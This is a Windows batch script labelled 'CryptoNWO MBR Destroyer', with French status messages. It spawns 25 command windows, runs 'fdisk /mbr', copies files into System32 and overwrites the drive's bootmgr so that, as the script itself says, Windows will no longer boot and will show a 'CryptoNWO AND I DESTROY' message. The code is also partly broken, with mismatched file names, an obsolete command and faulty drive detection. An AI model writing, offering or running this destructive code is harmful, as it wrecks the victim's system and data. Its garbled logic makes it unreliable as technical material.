start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
start cmd.exe
@echo off
title CryptoNWO MBR Destroyer
color 0A
echo Preparation du MBR de destruction...
echo Hello Everyone, It's CryptoNWO AND I DESTROY > bootmsg.txt
echo.
echo Creation du secteur de boot...
echo BB BB BB BB BB BB BB BB BB BB BB BB BB BB BB BB > boot.bin
echo.
echo Injection du message dans le secteur...
copy /b boot.bin,bootmsg.txt final_boot.bin
echo.
fdisk /mbr >nul 2>&1
copy /b finalboot.bin C:\Windows\System32\mbrbackup.bin
echo.
echo Execution de l'ecriture MBR...
fsutil fsinfo drives > drives.txt
set /a DRIVE=1
for /f "tokens=1,2 delims==" %%a in ('wmic logicaldisk get DeviceID^,DriveType') do ( if %%b==3 set DRIVE=%%a )
set DRIVE=%DRIVE:~0,1%
set DRIVE=%DRIVE:~0,1%
if "%DRIVE%"=="" set DRIVE=C
echo Ecris le MBR sur %DRIVE%...
copy /b final_boot.bin %DRIVE%:\bootmgr
echo.
echo Le MBR est remplace. Au prochain redemarrage, Windows ne demarrera plus.
echo Vous verrez: Hello Everyone, It's CryptoNWO AND I DESTROY
pause
del /f /q boot.bin bootmsg.txt final_boot.bin drives.txt
exit